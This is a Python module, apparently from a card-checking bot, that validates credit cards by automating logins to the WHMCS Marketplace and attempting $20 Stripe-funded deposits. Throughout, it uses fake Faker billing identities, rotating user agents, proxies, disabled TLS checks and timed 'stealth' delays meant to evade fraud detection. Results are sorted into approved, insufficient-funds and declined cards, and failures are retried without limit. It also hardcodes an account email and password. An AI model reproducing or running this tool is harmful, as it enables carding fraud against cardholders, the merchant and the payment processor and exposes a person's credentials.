"""
Stripe Charge CCN Gateway using marketplace.whmcs.com
Charges $20 via WHMCS Marketplace Stripe integration
"""

import requests
import re
import json
import random
import asyncio
import time
import os
from typing import Dict, Any, Tuple
from bs4 import BeautifulSoup
from faker import Faker
from .base import BaseGateway
from .utils import validate_card_format, get_card_info

# Import stealth utilities for human behavior simulation
def random_delay_sync(min_seconds: float = 0.3, max_seconds: float = 2.5):
    """Synchronous random delay for human-like behavior"""
    delay = random.uniform(min_seconds, max_seconds)
    time.sleep(delay)

def simulate_mouse_movement_delay():
    """Simulate mouse movement time (0.2-0.8s)"""
    time.sleep(random.uniform(0.2, 0.8))

def simulate_form_fill_delay():
    """Simulate form field typing time (1.5-5s)"""
    time.sleep(random.uniform(1.5, 5.0))

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
}

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
]

def get_random_user_agent():
    """Get a random User-Agent from the list"""
    return random.choice(USER_AGENTS)


class StripeCCNGateway(BaseGateway):
    """
    Stripe Charge CCN Gateway using marketplace.whmcs.com
    Tests CVV validation through WHMCS Marketplace
    """
    
    @property
    def name(self) -> str:
        return "Stripe Charge CCN"
    
    @property
    def code(self) -> str:
        return "stripe_charge_ccn"
    
    @property
    def description(self) -> str:
        return "Stripe CCN charge via marketplace.whmcs.com ($20 deposit)"
    
    def __init__(self):
        self.stripe_key = 'pk_live_51HqW4xKKb1V9fDTNDNKKD-BAvlzjrFN1kRyRfkzqHOmKN4xuE'
        self.email = os.getenv('WHMCS_EMAIL', 'fathi.wbs@gmail.com')
        self.password = os.getenv('WHMCS_PASSWORD', 'fathi.wbs@gmail.com')
        self.faker = Faker('en_US')  # Initialize Faker for generating random data
    
    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using Stripe Charge CCN (marketplace.whmcs.com) flow
        """
        print("\n" + "=" * 60)
        print("🚀 STRIPE CHARGE CCN GATEWAY (MARKETPLACE.WHMCS.COM)")
        print("=" * 60)
        
        is_valid, validation_message = validate_card_format(card_number, exp_month, exp_year, cvv)
        
        if not is_valid:
            return {
                'status': 'Error',
                'message': validation_message,
                'response': validation_message,
                'gateway': self.code
            }
        
        try:
            # Generate random billing information using Faker
            billing_name = self.faker.name()
            billing_zip = self.faker.zipcode()
            
            card_info = get_card_info(card_number[:6])
            
            print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
            print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
            print(f"👤 Billing Name: {billing_name}")
            print(f"📍 Billing ZIP: {billing_zip}")
            print("=" * 60)
            
            user_agent = get_random_user_agent()
            session = requests.Session()
            session.verify = False
            if PROXY_CONFIG.get('http'):
                session.proxies.update(PROXY_CONFIG)
            
            # Step 1: Get login page and extract token
            print("\n[Step 1] Getting login page...")
            print("=" * 60)
            
            headers_step1 = {
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Pragma': 'no-cache',
            }
            
            response_step1 = session.get(
                'https://marketplace.whmcs.com/user/login',
                headers=headers_step1,
                timeout=30
            )
            
            print(f"Status Code: {response_step1.status_code}")
            
            if response_step1.status_code != 200:
                print(f"❌ Failed to get login page: {response_step1.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "HTTP error on login page"
                )
            
            soup = BeautifulSoup(response_step1.text, 'html.parser')
            token_input = soup.find('input', {'name': '_token'})
            
            if not token_input or not token_input.get('value'):
                print("❌ Token not found in login page")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Token not found"
                )
            
            token = token_input.get('value')
            print(f"✅ Login Token: {token[:30]}...")
            
            # ✅ STEALTH: Simulate reading login page and filling form
            print("💭 Simulating human behavior: reading login page...")
            random_delay_sync(1.0, 2.0)  # Read login page
            print("💭 Simulating human behavior: typing email...")
            simulate_form_fill_delay()  # Type email
            print("💭 Simulating human behavior: typing password...")
            simulate_form_fill_delay()  # Type password
            simulate_mouse_movement_delay()  # Move mouse to Login button
            
            # Step 2: Login
            print("\n[Step 2] Logging in...")
            print("=" * 60)
            
            headers_step2 = {
                'Host': 'marketplace.whmcs.com',
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://marketplace.whmcs.com',
                'Referer': 'https://marketplace.whmcs.com/user/login',
                'Cache-Control': 'max-age=0',
            }
            
            login_data = {
                '_token': token,
                'email': self.email,
                'password': self.password
            }
            
            response_step2 = session.post(
                'https://marketplace.whmcs.com/user/login',
                headers=headers_step2,
                data=login_data,
                timeout=30
            )
            
            print(f"Status Code: {response_step2.status_code}")
            
            if response_step2.status_code not in [200, 302]:
                print(f"❌ Login failed: {response_step2.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Login failed"
                )
            
            print("✅ Logged in successfully")
            
            # ✅ STEALTH: Simulate waiting for redirect and loading
            print("💭 Simulating human behavior: waiting for page load...")
            random_delay_sync(1.5, 2.5)  # Wait for redirect/loading
            
            # Step 3: Get deposit page and extract token2
            print("\n[Step 3] Getting deposit page...")
            print("=" * 60)
            
            headers_step3 = {
                'Host': 'marketplace.whmcs.com',
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Referer': 'https://marketplace.whmcs.com/account',
            }
            
            response_step3 = session.get(
                'https://marketplace.whmcs.com/account/deposit',
                headers=headers_step3,
                timeout=30
            )
            
            print(f"Status Code: {response_step3.status_code}")
            
            if response_step3.status_code != 200:
                print(f"❌ Failed to get deposit page: {response_step3.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Deposit page error"
                )
            
            soup2 = BeautifulSoup(response_step3.text, 'html.parser')
            token2_input = soup2.find('input', {'name': '_token'})
            
            if not token2_input or not token2_input.get('value'):
                print("❌ Token2 not found in deposit page")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Token2 not found"
                )
            
            token2 = token2_input.get('value')
            print(f"✅ Deposit Token: {token2[:30]}...")
            
            # Extract Stripe Public Key from the page
            stripe_key_match = re.search(r'pk_live_[A-Za-z0-9]+', response_step3.text)
            if stripe_key_match:
                actual_stripe_key = stripe_key_match.group(0)
                print(f"✅ Extracted Stripe Key: {actual_stripe_key[:30]}...")
            else:
                print(f"⚠️ Could not extract Stripe key from page, using default: {self.stripe_key[:30]}...")
                actual_stripe_key = self.stripe_key
            
            # ✅ STEALTH: Simulate reading deposit page
            print("💭 Simulating human behavior: reading deposit options...")
            random_delay_sync(1.5, 3.0)  # Read deposit page and terms
            
            # Step 4: Get Stripe identifiers (muid, guid, sid)
            print("\n[Step 4] Getting Stripe identifiers...")
            print("=" * 60)
            
            stripe_payload = "%7B%22v2%22%3A1%2C%22id%22%3A%22cdf60798954f5929ce4af741fb735d18%22%2C%22t%22%3A19.6%2C%22tag%22%3A%22%24npm_package_version%22%2C%22src%22%3A%22js%22%2C%22a%22%3Anull%2C%22b%22%3A%7B%22a%22%3A%22https%3A%2F%2F9BcCY6vr88l_-ORf736Bn27L--p74xPojHzt8ZbsHvs.TKkb1V9fDTNDNKKD-BAvlzjrFN1kRyRfkzqHOmKN4xuE.g2u9-hqZvGIqYJcPlPfwJAf-v3Rgy"
            
            headers_step4 = {
                'Host': 'm.stripe.com',
                'User-Agent': user_agent,
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'text/plain;charset=UTF-8',
                'Origin': 'https://m.stripe.network',
                'Referer': 'https://m.stripe.network/',
            }
            
            response_step4 = session.post(
                'https://m.stripe.com/6',
                headers=headers_step4,
                data=stripe_payload,
                timeout=30
            )
            
            print(f"Status Code: {response_step4.status_code}")
            
            if response_step4.status_code != 200:
                print(f"❌ Failed to get Stripe identifiers: {response_step4.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Stripe identifiers error"
                )
            
            try:
                stripe_json = response_step4.json()
                muid = stripe_json.get('muid', '')
                guid = stripe_json.get('guid', '')
                sid = stripe_json.get('sid', '')
                
                print(f"✅ muid: {muid[:20]}...")
                print(f"✅ guid: {guid[:20]}...")
                print(f"✅ sid: {sid[:20]}...")
                
            except json.JSONDecodeError:
                print("❌ Failed to parse Stripe identifiers")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Invalid JSON from Stripe"
                )
            
            # ✅ STEALTH: Simulate loading Stripe payment form
            print("💭 Simulating human behavior: loading payment form...")
            random_delay_sync(0.5, 1.0)  # Loading Stripe elements
            
            # Step 5: Create Payment Method in Stripe
            print("\n[Step 5] Creating Payment Method in Stripe...")
            print("=" * 60)
            print(f"Card: ****{card_number[-4:]}")
            print(f"Expiry: {exp_month}/{exp_year}")
            
            # ✅ STEALTH: Simulate typing card details (card number, expiry, CVV)
            print("💭 Simulating human behavior: entering card number...")
            simulate_form_fill_delay()  # Type card number (1.5-5s)
            print("💭 Simulating human behavior: entering expiry date...")
            simulate_form_fill_delay()  # Type expiry date
            print("💭 Simulating human behavior: entering CVV...")
            simulate_form_fill_delay()  # Type CVV
            print("💭 Simulating human behavior: double-checking card details...")
            random_delay_sync(0.5, 1.0)  # Double-check details
            
            headers_step5 = {
                'Host': 'api.stripe.com',
                'User-Agent': user_agent,
                'Accept': 'application/json',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://js.stripe.com',
                'Referer': 'https://js.stripe.com/',
            }
            
            client_session_id = '04f57f3f-3e59-46d3-b1ea-a9fd4a1c0812'
            
            stripe_data = {
                'type': 'card',
                'billing_details[name]': billing_name,
                'card[number]': card_number,
                'card[exp_month]': exp_month,
                'card[exp_year]': exp_year,
                'guid': guid,
                'muid': muid,
                'sid': sid,
                'payment_user_agent': 'stripe.js/a28b4dac1e; stripe-js-v3/a28b4dac1e; split-card-element',
                'referrer': 'https://marketplace.whmcs.com',
                'client_attribution_metadata[client_session_id]': client_session_id,
                'client_attribution_metadata[merchant_integration_source]': 'elements',
                'client_attribution_metadata[merchant_integration_version]': '2021',
                'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
                'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
                'client_attribution_metadata[payment_method_selection_flow]': 'automatic',
                'key': actual_stripe_key
            }
            
            response_step5 = session.post(
                'https://api.stripe.com/v1/payment_methods',
                headers=headers_step5,
                data=stripe_data,
                timeout=30
            )
            
            print(f"Status Code: {response_step5.status_code}")
            
            if response_step5.status_code != 200:
                print(f"❌ Failed to create payment method: {response_step5.status_code}")
                try:
                    error_response = response_step5.json()
                    error_detail = error_response.get('error', {})
                    error_message = error_detail.get('message', 'Unknown error')
                    error_code = error_detail.get('code', 'unknown')
                    print(f"❌ Stripe Error Code: {error_code}")
                    print(f"❌ Stripe Error Message: {error_message}")
                    print(f"❌ Full Response: {response_step5.text[:500]}")
                except:
                    print(f"❌ Raw Response: {response_step5.text[:500]}")
                
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Payment method creation error"
                )
            
            try:
                pm_response = response_step5.json()
                payment_method_id = pm_response.get('id')
                
                if not payment_method_id:
                    error_data = pm_response.get('error', {})
                    error_message = error_data.get('message', 'Unknown error')
                    error_code = error_data.get('code', '')
                    
                    print(f"❌ Stripe error: {error_message}")
                    
                    # Handle specific error cases
                    if 'incorrect' in error_message.lower() or 'invalid' in error_message.lower():
                        return {
                            'status': 'Declined',
                            'message': error_message,
                            'response': error_message,
                            'bin_info': card_info,
                            'gateway': self.code
                        }
                    
                    return await self._retry_check(
                        card_number, exp_month, exp_year, cvv, user_id,
                        turbo_mode, retry_count, max_retries, error_message
                    )
                
                print(f"✅ Payment Method ID: {payment_method_id}")
                
            except json.JSONDecodeError:
                print("❌ Failed to parse payment method response")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Invalid JSON from Stripe API"
                )
            
            # ✅ STEALTH: Simulate final review before submitting deposit
            print("💭 Simulating human behavior: reviewing deposit amount...")
            random_delay_sync(2.0, 4.0)  # Final review of $20 deposit
            print("💭 Simulating human behavior: clicking deposit button...")
            simulate_mouse_movement_delay()  # Move mouse to Deposit button
            
            # Step 6: Submit deposit intent
            print("\n[Step 6] Submitting deposit intent...")
            print("=" * 60)
            
            headers_step6 = {
                'Host': 'marketplace.whmcs.com',
                'User-Agent': user_agent,
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'Origin': 'https://marketplace.whmcs.com',
                'Referer': 'https://marketplace.whmcs.com/account/deposit',
                'X-Requested-With': 'XMLHttpRequest',
            }
            
            deposit_data = {
                '_token': token2,
                'name': billing_name,
                'zip': billing_zip,
                'promo_code_cc': '',
                'auto_top_up_threshold': '10',
                'auto_top_up_amount': '20.00',
                'amount': '20.00',
                'paymethod': payment_method_id
            }
            
            response_step6 = session.post(
                'https://marketplace.whmcs.com/account/deposit/intent',
                headers=headers_step6,
                data=deposit_data,
                timeout=30
            )
            
            print(f"Status Code: {response_step6.status_code}")
            
            if response_step6.status_code != 200:
                print(f"❌ Failed to submit deposit: {response_step6.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Deposit submission error"
                )
            
            response_text = response_step6.text
            
            print("=" * 60)
            print("#FATHIAZZAM KEYCHECK")
            print("=" * 60)
            print(f"📋 Response: {response_text[:300]}...")
            
            # Parse response for card status
            try:
                result_json = response_step6.json()
                error_message = result_json.get('errorMessage', '')
                
                # Check for success
                if '"success":true' in response_text or result_json.get('success') == True:
                    return {
                        'status': 'Approved',
                        'message': 'Charged $20 Successfully!',
                        'response': 'Charged $20 Successfully!',
                        'bin_info': card_info,
                        'gateway': self.code
                    }
                
                # Check for CVV error (insufficient funds)
                elif 'Your card has insufficient funds' in response_text or 'insufficient funds' in error_message.lower():
                    return {
                        'status': 'CVV',
                        'message': 'Insufficient Funds',
                        'response': 'Insufficient Funds',
                        'bin_info': card_info,
                        'gateway': self.code
                    }
                
                # Check for declined
                elif '"success":false' in response_text or result_json.get('success') == False:
                    # Try to extract error message
                    msg = error_message if error_message else 'Card Declined'
                    
                    return {
                        'status': 'Declined',
                        'message': msg,
                        'response': msg,
                        'bin_info': card_info,
                        'gateway': self.code
                    }
                
                else:
                    print("❌ Unknown response - retrying...")
                    return await self._retry_check(
                        card_number, exp_month, exp_year, cvv, user_id,
                        turbo_mode, retry_count, max_retries, "Unknown response"
                    )
                
            except json.JSONDecodeError:
                # If not JSON, check text patterns
                if '"success":true' in response_text:
                    return {
                        'status': 'Approved',
                        'message': 'Charged $20 Successfully!',
                        'response': 'Charged $20 Successfully!',
                        'bin_info': card_info,
                        'gateway': self.code
                    }
                elif 'Your card has insufficient funds' in response_text:
                    return {
                        'status': 'CVV',
                        'message': 'Insufficient Funds',
                        'response': 'Insufficient Funds',
                        'bin_info': card_info,
                        'gateway': self.code
                    }
                else:
                    print("❌ Failed to parse response - retrying...")
                    return await self._retry_check(
                        card_number, exp_month, exp_year, cvv, user_id,
                        turbo_mode, retry_count, max_retries, "Parse error"
                    )
        
        except requests.exceptions.ProxyError as e:
            print(f"❌ Proxy Error: {str(e)}")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Proxy error"
            )
        
        except requests.exceptions.Timeout:
            print("❌ Request Timeout")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Timeout"
            )
        
        except requests.exceptions.RequestException as e:
            print(f"❌ Request Error: {str(e)}")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, f"Request error: {str(e)}"
            )
        
        except Exception as e:
            print(f"❌ Unexpected Error: {str(e)}")
            import traceback
            traceback.print_exc()
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, f"Unexpected error: {str(e)}"
            )
    
    async def _retry_check(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool,
        retry_count: int,
        max_retries: int,
        error_reason: str
    ) -> Dict[str, Any]:
        """Infinite retry logic"""
        retry_count += 1
        print(f"🔄 Retrying... (Attempt #{retry_count}) - Reason: {error_reason}")
        await asyncio.sleep(2)
        
        return await self.check_card(
            card_number=card_number,
            exp_month=exp_month,
            exp_year=exp_year,
            cvv=cvv,
            user_id=user_id,
            turbo_mode=turbo_mode,
            retry_count=retry_count,
            max_retries=max_retries
        )
